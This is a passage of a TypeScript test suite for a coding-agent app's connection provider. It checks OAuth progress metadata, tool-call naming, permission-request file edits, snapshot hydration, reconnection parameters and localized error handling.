          raw_output: null,
        } as EventEnvelope)
      update(progress)
      expect(call()?.status).toBe("inprogress")
      expect(call()?.title).toBe("mcp__notion__authenticate")
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toMatchObject({
        phase: "waiting",
        url,
      })
      const { buildStreamingTurnsFromLiveMessage } =
        await import("@/stores/conversation-runtime-store")
      const { adaptMessageTurn } =
        await import("@/lib/adapters/ai-elements-adapter")
      const { MOCKUP_ADAPTER_TEXT } =
        await import("@/lib/activity/__fixtures__/mockup-turn")
      const built = buildStreamingTurnsFromLiveMessage(
        42,
        h.store!.getConnection(TAB)!.liveMessage!
      )
      const adapted = adaptMessageTurn(
        built.turns[0]!,
        MOCKUP_ADAPTER_TEXT,
        true,
        new Set(["auth-1"])
      )
      expect(adapted.content.find((p) => p.type === "tool-call")).toMatchObject(
        {
          toolName: "mcp__notion__authenticate",
          meta: { "codeg.kimiMcpOAuth": { phase: "waiting", url } },
        }
      )
      update("Authorized — reconnecting notion…")
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toMatchObject({
        phase: "reconnecting",
        url: null,
      })
      update(null, "failed")
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toBeNull()
      update(progress)
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toBeNull()
      emit({
        type: "tool_call_update",
        tool_call_id: "late-auth",
        title: "mcp__notion__authenticate",
        status: "inprogress",
        content: null,
        raw_input: "{}",
        raw_output: null,
        meta: {
          "codeg.kimiMcpOAuth": {
            toolName: "mcp__notion__authenticate",
            server: "notion",
            phase: "waiting",
            url,
          },
        },
      } as EventEnvelope)
      const late = h
        .store!.getConnection(TAB)!
        .liveMessage?.content.find(
          (b) => b.type === "tool_call" && b.info.tool_call_id === "late-auth"
        )
      expect(
        late?.type === "tool_call"
          ? late.info.meta?.["codeg.kimiMcpOAuth"]
          : undefined
      ).toBeNull()
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it("keeps a seen Kimi OAuth binding across a newer snapshot and re-derives its link", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "kimi_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    const url =
      "https://auth.example.test/authorize?state=a%2Bb&redirect_uri=http%3A%2F%2F127.0.0.1%3A43127%2Fcallback"
    const progress = `Open this URL in your browser to authorize "notion":\n\n${url}\n\nWaiting for the OAuth callback (timeout 15 min). If you cancel, call this tool again to restart the flow.`
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    } as EventEnvelope)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "auth-1",
      title: "mcp__notion__authenticate",
      kind: "other",
      status: "pending",
      content: null,
      raw_input: null,
      raw_output: null,
    } as EventEnvelope)
    const info = (
      id: string,
      title: string,
      status: string,
      meta: Record<string, unknown> | null = null
    ) => ({
      type: "tool_call" as const,
      info: {
        tool_call_id: id,
        title,
        kind: "other",
        status,
        content: "{}",
        raw_input: "{}",
        raw_output_chunks: [],
        raw_output_total_bytes: 0,
        locations: null,
        meta,
        images: [],
      },
    })
    const hydrate = (eventSeq: number, content: unknown[]) => {
      h.denormalizeSnapshot.mockReturnValue({
        ...snapshotBase(),
        status: "prompting",
        hasPrompted: true,
        eventSeq,
        liveMessage: { id: "lm", role: "assistant", content, startedAt: 1 },
      })
      hydrateSnapshot(handlers, {
        event_seq: eventSeq,
      } as unknown as LiveSessionSnapshot)
    }
    const call = (id: string) => {
      const block = h
        .store!.getConnection(TAB)!
        .liveMessage?.content.find(
          (b) => b.type === "tool_call" && b.info.tool_call_id === id
        )
      return block?.type === "tool_call" ? block.info : null
    }
    // The snapshot keeps Kimi's latest status as the title (the backend's
    // `KimiToolTitles`); the URL comes from it, not from earlier local state.
    hydrate(10, [
      info("auth-1", progress, "in_progress", { keep: 1 }),
      // Never seen opening: fails closed even with the very same status text.
      info("auth-2", progress, "in_progress"),
    ])
    expect(call("auth-1")?.title).toBe("mcp__notion__authenticate")
    expect(call("auth-1")?.meta).toMatchObject({
      keep: 1,
      "codeg.kimiMcpOAuth": { phase: "waiting", url, server: "notion" },
    })
    expect(call("auth-2")?.meta?.["codeg.kimiMcpOAuth"]).toBeUndefined()
    hydrate(20, [
      info("auth-1", "Authorized — reconnecting notion…", "in_progress"),
    ])
    expect(call("auth-1")?.meta?.["codeg.kimiMcpOAuth"]).toMatchObject({
      phase: "reconnecting",
      url: null,
    })
    hydrate(30, [info("auth-1", "Authenticating notion", "completed")])
    expect(call("auth-1")?.meta?.["codeg.kimiMcpOAuth"]).toBeNull()
    hydrate(40, [info("auth-1", progress, "in_progress")])
    expect(call("auth-1")?.meta?.["codeg.kimiMcpOAuth"]).toBeUndefined()
  })

  it("keeps a Monitor a monitor through the frames that announce it", async () => {
    // claude-agent-acp 0.98.0, recorded: the call is announced by its tool
    // name with no input, and the input follows in an update that names no
    // tool. That input's `command` alone would read as a shell command.
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    // Tool-call updates flush on the next frame; run frames by hand.
    const frames: FrameRequestCallback[] = []
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      frames.push(cb)
      return frames.length
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})
    const runFrames = () =>
      act(() => {
        while (frames.length > 0) frames.shift()!(0)
      })

    try {
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })

      const handlers = latestAttachHandlers()
      const liveCall = () => {
        const block = h
          .store!.getConnection(TAB)!
          .liveMessage?.content.find(
            (b) => b.type === "tool_call" && b.info.tool_call_id === "toolu_m"
          )
        return block?.type === "tool_call" ? block.info : null
      }
      const liveName = () => {
        const call = liveCall()
        return call
          ? inferLiveToolName({
              title: call.title,
              kind: call.kind,
              rawInput: call.raw_input,
              meta: call.meta,
            })
          : null
      }
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "toolu_m",
        title: "Monitor",
        kind: "other",
        status: "pending",
        content: null,
        raw_input: null,
        raw_output: null,
        meta: { claudeCode: { toolName: "Monitor" } },
      })
      runFrames()
      expect(liveName()).toBe("monitor")

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_m",
        title: null,
        status: null,
        content: null,
        raw_input: JSON.stringify({
          command: "for i in 1 2 3; do echo event-$i; sleep 2; done",
          description: "probe monitor",
        }),
        raw_output: null,
      })
      runFrames()
      expect(liveCall()?.raw_input).toContain("echo event-$i")
      expect(liveName()).toBe("monitor")

      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_m",
        title: null,
        status: "completed",
        content:
          "Monitor started (task bttyx34fg, expires in 5m unless the source ends first; you get one notice at expiry — re-arm if you still need the watch). You will be notified on each event.",
        raw_input: null,
        raw_output: null,
      })
      runFrames()
      expect(liveCall()?.status).toBe("completed")
      expect(liveName()).toBe("monitor")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })

  it("never lends a permission request another file's edit text", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit a.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/a.ts",
        old_string: "a0",
        new_string: "a1",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit b.ts",
        // camelCase spellings, another file.
        rawInput: { filePath: "/tmp/x/b.ts", oldString: "b0", newString: "b1" },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges).toHaveLength(1)
    expect(parsed.fileChanges[0]).toMatchObject({
      path: "/tmp/x/b.ts",
      oldText: "b0",
      newText: "b1",
    })
  })

  it("does not fill a text-less request from a live input about another file", async () => {
    // The path guard on its own: the request carries no edit text at all, so
    // only the file comparison stands between it and the live input's text.
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit a.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/a.ts",
        old_string: "a0",
        new_string: "a1",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit b.ts",
        rawInput: { file_path: "/tmp/x/b.ts" },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges).toHaveLength(1)
    expect(parsed.fileChanges[0]).toMatchObject({
      path: "/tmp/x/b.ts",
      oldText: "",
      newText: "",
    })
  })

  it("leaves a permission request's own edit text alone", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit a.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/a.ts",
        old_string: "stale",
        new_string: "stale",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit a.ts",
        // An older adapter sends the whole input: it is authoritative.
        rawInput: {
          file_path: "/tmp/x/a.ts",
          old_string: "a",
          new_string: "b",
        },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges[0]).toMatchObject({ oldText: "a", newText: "b" })
  })

  it("backfills an already-open permission request when tool input arrives later", async () => {
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      cb(0)
      return 1
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})

    try {
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })

      const handlers = latestAttachHandlers()

      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "permission_request",
        request_id: "req-2",
        tool_call: {
          kind: "execute",
          status: "pending",
          toolCallId: "call_2",
        },
        options: [],
      })

      expect(
        parsePermissionToolCall(
          h.store!.getConnection(TAB)!.pendingPermission?.tool_call
        ).command
      ).toBeNull()

      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "call_2",
        title: "Bash",
        status: "pending",
        content: null,
        raw_input: JSON.stringify({ command: "pnpm build" }),
        raw_output: null,
      })

      expect(
        parsePermissionToolCall(
          h.store!.getConnection(TAB)!.pendingPermission?.tool_call
        ).command
      ).toBe("pnpm build")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })

  it("hydrates snapshot permission details from active tool call input", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: "sess-1",
      modes: null,
      configOptions: null,
      availableCommands: [],
      usage: null,
      liveMessage: {
        id: "live-1",
        role: "assistant",
        startedAt: 0,
        content: [
          {
            type: "tool_call",
            info: {
              tool_call_id: "call_snapshot",
              title: "Bash",
              kind: "execute",
              status: "pending",
              content: null,
              raw_input: JSON.stringify({
                command: "pnpm test -- --runInBand",
                cwd: "/tmp/x",
              }),
              raw_output_chunks: [],
              raw_output_total_bytes: 0,
              locations: null,
              meta: null,
              images: [],
            },
          },
        ],
      },
      pendingPermission: {
        request_id: "req-snapshot",
        tool_call: {
          kind: "execute",
          status: "pending",
          toolCallId: "call_snapshot",
        },
        options: [],
      },
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: true,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 5,
      activeDelegations: [],
      toolWatchdogProjections: {},
      delegatedChildren: [],
    })
    hydrateSnapshot(handlers, {
      connection_id: "spawned-conn",
      conversation_id: null,
      folder_id: null,
      status: "connected",
      external_id: "sess-1",
      live_message: {
        id: "live-1",
        role: "assistant",
        started_at: new Date(0).toISOString(),
        content: [{ kind: "tool_call_ref", tool_call_id: "call_snapshot" }],
      },
      active_tool_calls: [
        {
          id: "call_snapshot",
          kind: "execute",
          label: "Bash",
          status: "pending",
          input: { command: "pnpm test -- --runInBand", cwd: "/tmp/x" },
          output: null,
          content: null,
          locations: null,
          meta: null,
        },
      ],
      pending_permission: {
        request_id: "req-snapshot",
        tool_call_id: "call_snapshot",
        tool_call: {
          kind: "execute",
          status: "pending",
          toolCallId: "call_snapshot",
        },
        options: [],
        created_at: new Date(0).toISOString(),
      },
      pending_question: null,
      pending_user_message: null,
      active_delegations: [],
      feedback: [],
      feedback_tool_available: false,
      modes: null,
      current_mode: null,
      config_options: null,
      prompt_capabilities: null,
      usage: null,
      fork_supported: false,
      available_commands: [],
      selectors_ready: true,
      config_stale: false,
      config_stale_kind: null,
      event_seq: 5,
    })

    const permission = h.store!.getConnection(TAB)!.pendingPermission
    const parsed = parsePermissionToolCall(permission?.tool_call)
    expect(parsed.title).toBe("Bash")
    expect(parsed.command).toBe("pnpm test -- --runInBand")
    expect(parsed.cwd).toBe("/tmp/x")
  })

  it("clears a pending permission when the turn completes", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-cancelled",
      tool_call: {
        kind: "execute",
        status: "pending",
        toolCallId: "call-cancelled",
      },
      options: [],
    })
    expect(h.store!.getConnection(TAB)!.pendingPermission).not.toBeNull()

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "cancelled",
      mark_awaiting_reply: false,
    })

    expect(h.store!.getConnection(TAB)!.pendingPermission).toBeNull()
  })
})

describe("AcpConnectionsProvider session load failures", () => {
  it("localizes legacy Codex CLI sessions and preserves the recovery code", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: "sess-1",
      message:
        "This Codex session was created by the legacy CLI runtime and cannot be resumed.",
      code: "legacy_cli_session",
    })

    const connection = h.store!.getConnection(TAB)
    expect(connection?.loadError).toMatch(
      /^backendErrors\.sessionLoadLegacyCliSession/
    )
    expect(connection?.loadErrorCode).toBe("legacy_cli_session")
  })
})

describe("AcpConnectionsProvider route override + conflict", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("sends conversationId and route override to acpConnect in exact parameter order", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/repo", undefined, 7, "native")
    })
    // Exact order: agentType, workingDir, sessionId, preferredModeId,
    // preferredConfigValues, conversationId, delegationRouteOverride,
    // ownerOperationId (null for main/non-detached).
    expect(h.acpConnect).toHaveBeenCalledWith(
      "codex",
      "/repo",
      undefined,
      undefined,
      {},
      7,
      "native",
      null
    )
    const conn = h.store!.getConnection(TAB)
    expect(conn?.conversationId).toBe(7)
    expect(conn?.delegationRouteOverride).toBe("native")
  })

  it("queued connect retry forwards ownerOperationId", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    let resolveFirst: ((id: string) => void) | undefined
    h.acpConnect.mockImplementationOnce(
      () =>
        new Promise<string>((resolve) => {
          resolveFirst = resolve
        })
    )
    h.acpConnect.mockResolvedValue("spawned-conn-2")
    await mountProvider()

    // First connect holds the in-flight slot.
    let firstDone: Promise<void> | undefined
    await act(async () => {
      firstDone = h.actions!.connect(
        TAB,
        "codex",
        "/repo",
        "sess-a",
        9,
        "native",
        null
      )
    })
    // Superseding detached request is queued while first is connecting.
    await act(async () => {
      void h.actions!.connect(
        TAB,
        "codex",
        "/repo",
        "sess-b",
        9,
        "native",
        "op-detached"
      )
    })
    await act(async () => {
      resolveFirst?.("spawned-conn-1")
      await firstDone
      // Flush queueMicrotask retry.
      await Promise.resolve()
      await Promise.resolve()
    })
    // Allow the queued retry to finish.
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
      await Promise.resolve()
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "codex",
      "/repo",
      "sess-b",
      undefined,
      {},
      9,
      "native",
      "op-detached"
    )
  })

  it("reapplyConfig disconnects then reconnects with stored boundConversationId + boundRouteOverride", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/repo", undefined, 42, "native")
    })
    const conn = h.store!.getConnection(TAB)
    expect(conn?.conversationId).toBe(42)
    expect(conn?.delegationRouteOverride).toBe("native")
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    h.acpConnect.mockClear()
    h.acpDisconnect.mockClear()

    let reapplied = false
    await act(async () => {
      reapplied = await h.actions!.reapplyConfig(TAB)
    })
    expect(reapplied).toBe(true)
    // Explicit disconnect of the live owner process first…
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", {
      origin: "config_reapply",
    })
    // …then reconnect reuses the stored conversation id + route override exactly
    // (sessionId is whatever the connection last held — typically from snapshot).
    expect(h.acpConnect).toHaveBeenCalledWith(
      "codex",
      "/repo",
      conn?.sessionId ?? undefined,
      undefined,
      {},
      42,
      "native",
      null
    )
  })

  it("attaches session_route_conflict detail as viewer without disconnect", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockRejectedValue({
      code: "session_route_conflict",
      message: "Session route conflict",
      detail: "existing-conn",
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/repo", "sess-1", 42, "codeg")
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.attach).toHaveBeenCalledWith(
      "existing-conn",
      { sinceSeq: undefined },
      expect.anything()
    )
    const conn = h.store!.getConnection(TAB)
    expect(conn?.isViewer).toBe(true)
    expect(conn?.connectionId).toBe("existing-conn")
  })

  it("advances lastAppliedSeq on EVENT_APPLIED without waking key subscribers before the stream batch flushes", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    let notifyCount = 0
    const unsub = h.store!.subscribeKey(TAB, () => {
      notifyCount += 1
    })

    // A content_delta queues into the 16ms streaming batch and synchronously
    // dispatches EVENT_APPLIED to advance lastAppliedSeq. Subscribers must not
    // be woken for the internal seq-dedup cursor alone.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "hello",
    })
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(2)
    expect(notifyCount).toBe(0)
    unsub()
  })
})

describe("AcpConnectionsProvider structured shell connect errors", () => {
  async function connectAndCatch() {
    await mountProvider()
    await act(async () => {
      // No conversationId → owner spawn via acpConnect.
      try {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      } catch {
        // connect rethrows after alerting; swallow for assertions.
      }
    })
  }

  it("localizes terminal_shell_unavailable from structured i18n_key", async () => {
    h.acpConnect.mockRejectedValue({
      code: "terminal_shell_unavailable",
      message: "selected terminal shell is unavailable",
      detail: "C:\\missing\\pwsh.exe",
      i18n_key: "backendErrors.terminalShellUnavailable",
      i18n_params: { shell: "PowerShell 7" },
    })

    await connectAndCatch()

    expect(h.toastError).toHaveBeenCalled()
    const call = h.toastError.mock.calls.find(
      (c) =>
        typeof c[1]?.description === "string" &&
        c[1].description.includes("backendErrors.terminalShellUnavailable")
    )
    expect(call).toBeTruthy()
    expect(call![1].description).toContain("shell=PowerShell 7")
    // Must not fall back to English message substring matching.
    expect(call![1].description).not.toMatch(
      /selected terminal shell is unavailable/i
    )
    expect(String(call![0])).toMatch(/connectFailedTitle/)
    expect(h.recordAlert).toHaveBeenCalled()
  })

  it("localizes terminal_shell_unsupported from structured i18n_key", async () => {
    h.acpConnect.mockRejectedValue({
      code: "terminal_shell_unsupported",
      message: "selected terminal shell is unsupported",
      detail: "C:\\tools\\mystery.exe",
      i18n_key: "backendErrors.terminalShellUnsupported",
      i18n_params: { shell: "mystery.exe" },
    })

    await connectAndCatch()

    expect(h.toastError).toHaveBeenCalled()
    const call = h.toastError.mock.calls.find(
      (c) =>
        typeof c[1]?.description === "string" &&
        c[1].description.includes("backendErrors.terminalShellUnsupported")
    )
    expect(call).toBeTruthy()
    expect(call![1].description).toContain("shell=mystery.exe")
    expect(call![1].description).not.toMatch(
      /selected terminal shell is unsupported/i
    )
    expect(String(call![0])).toMatch(/connectFailedTitle/)
  })

  it("still surfaces SDK-missing alert for legacy install string", async () => {
    h.acpConnect.mockRejectedValue(
      "Codex is not installed. Please install it in Agent Settings."
    )

    await connectAndCatch()

    const call = h.toastError.mock.calls.find((c) => {
      const title = typeof c[0] === "string" ? c[0] : ""
      const detail =
        typeof c[1]?.description === "string" ? c[1].description : ""
      return (
        title.includes("blocked.sdkMissing") ||
        title.includes("blocked.adapterMissing") ||
        detail.includes("is not installed") ||
        detail.includes("agentsSetupHint")
      )
    })
    expect(call).toBeTruthy()
    expect(String(call![1].description)).toMatch(/agentsSetupHint/)
    expect(call![1].action).toBeTruthy()
    expect(call![1].action.label).toMatch(/openAgentsSettings/)
  })
})

describe("AcpConnectionsProvider terminal shell config stale", () => {
  it("applies session_config_stale terminal_shell into connection state", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_stale",
      stale: true,
      kind: "terminal_shell",
    })

    const connection = h.store!.getConnection(TAB)
    expect(connection?.configStale).toBe(true)
    expect(connection?.configStaleKind).toBe("terminal_shell")
    expect(connection?.configStaleDismissed).toBe(false)
  })
})

describe("AcpConnectionsProvider continuation waiting projection", () => {
  const waiting = {
    conversation_id: 42,
    state: "waiting" as const,
    generation: 2,
    armed_at: "2026-01-01T00:00:00.000Z",
    wake_at: "2026-01-01T00:04:00.000Z",
  }

  it("hydrates waitingForSubagents from snapshot without changing status", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: "s1",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      selectorsReady: true,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      backgroundOutstanding: 0,
      eventSeq: 5,
      activeDelegations: [],
      toolWatchdogProjections: {},
      delegationRoute: null,
      waitingForSubagents: waiting,
    })

    hydrateSnapshot(latestAttachHandlers(), {
      connection_id: "spawned-conn",
      conversation_id: 42,
      folder_id: 1,
      status: "connected",
      external_id: "s1",
      live_message: null,
      active_tool_calls: [],
      pending_permission: null,
      modes: null,
      current_mode: null,
      config_options: null,
      prompt_capabilities: null,
      usage: null,
      fork_supported: false,
      available_commands: [],
      selectors_ready: true,
      event_seq: 5,
      waiting_for_subagents: waiting,
    })

    const connection = h.store!.getConnection(TAB)
    expect(connection?.waitingForSubagents).toEqual(waiting)
    expect(connection?.status).toBe("connected")
  })

  it("applies continuation_waiting_changed live events independently of status", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // Ensure connected first.
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })

    emitAcpEvent(latestAttachHandlers(), {
      seq: 2,
      connection_id: "spawned-conn",
      type: "continuation_waiting_changed",
      conversation_id: 42,
      waiting,
    })

    const connection = h.store!.getConnection(TAB)
    expect(connection?.waitingForSubagents).toEqual(waiting)
    expect(connection?.status).toBe("connected")

    emitAcpEvent(latestAttachHandlers(), {
      seq: 3,
      connection_id: "spawned-conn",
      type: "continuation_waiting_changed",
      conversation_id: 42,
      waiting: null,
    })
    expect(h.store!.getConnection(TAB)?.waitingForSubagents).toBeNull()
  })

  it("localizes live parent-loss, drain-timeout, and generic continuation errors", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw parent lost",
      agent_type: "claude_code",
      code: "parent_connection_lost",
      terminal: false,
    })
    expect(h.store!.getConnection(TAB)!.error).toContain(
      "backendErrors.parentConnectionLost"
    )
    expect(h.store!.getConnection(TAB)!.error).not.toMatch(/raw parent lost/i)
    expect(String(h.toastError.mock.calls.at(-1)?.[0])).toContain(
      "backendErrors.parentConnectionLost"
    )

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw drain",
      agent_type: "claude_code",
      code: "suspend_drain_timeout",
      terminal: false,
    })
    expect(h.store!.getConnection(TAB)!.error).toContain(
      "backendErrors.suspendDrainTimeout"
    )

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw arm failed",
      agent_type: "claude_code",
      code: "arm_failed",
      terminal: false,
    })
    expect(h.store!.getConnection(TAB)!.error).toContain(
      "backendErrors.continuationFailed"
    )
  })
})

describe("AcpConnectionsProvider liveMessage sink (mirror out of React)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      // No conversationId → skip discovery → owner spawn (acpConnect).
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("fires with isLive=true and a fresh non-null liveMessage when a turn starts", async () => {
    const handlers = await connectOwner()
    const calls: Array<{ content: unknown; isLive: boolean }> = []
    h.actions!.registerLiveMessageSink(TAB, (lm, isLive) => {
      calls.push({ content: lm.content, isLive })
    })

    // status → prompting resets liveMessage to a fresh empty assistant message.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    expect(calls).toHaveLength(1)
    expect(calls[0]!.isLive).toBe(true)
    expect(calls[0]!.content).toEqual([])
    expect(h.recordFrontendTurnTrace).toHaveBeenCalledWith(
      expect.objectContaining({
        phase: "prompting_frame",
        contextKey: TAB,
        connectionId: "spawned-conn",
        eventSeq: 1,
        receivedAtMs: expect.any(Number),
        elapsedMs: expect.any(Number),
        sinkRegistered: true,
      })
    )
    expect(h.recordFrontendTurnTrace).toHaveBeenCalledWith(
      expect.objectContaining({
        phase: "live_published",
        contextKey: TAB,
        connectionId: "spawned-conn",
        eventSeq: 1,
        canonicalAccepted: true,
        transcriptPublished: false,
      })
    )
  })

  it("relays a subsequent liveMessage change (tool call appended) to the sink", async () => {
    const handlers = await connectOwner()
    const calls: Array<{ len: number; isLive: boolean }> = []
    h.actions!.registerLiveMessageSink(TAB, (lm, isLive) => {
      calls.push({ len: lm.content.length, isLive })
    })

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_1",
      title: "Bash",
      kind: "execute",
      status: "pending",
      content: null,
      raw_input: "{}",
      raw_output: null,
    })

    expect(calls.length).toBeGreaterThanOrEqual(2)
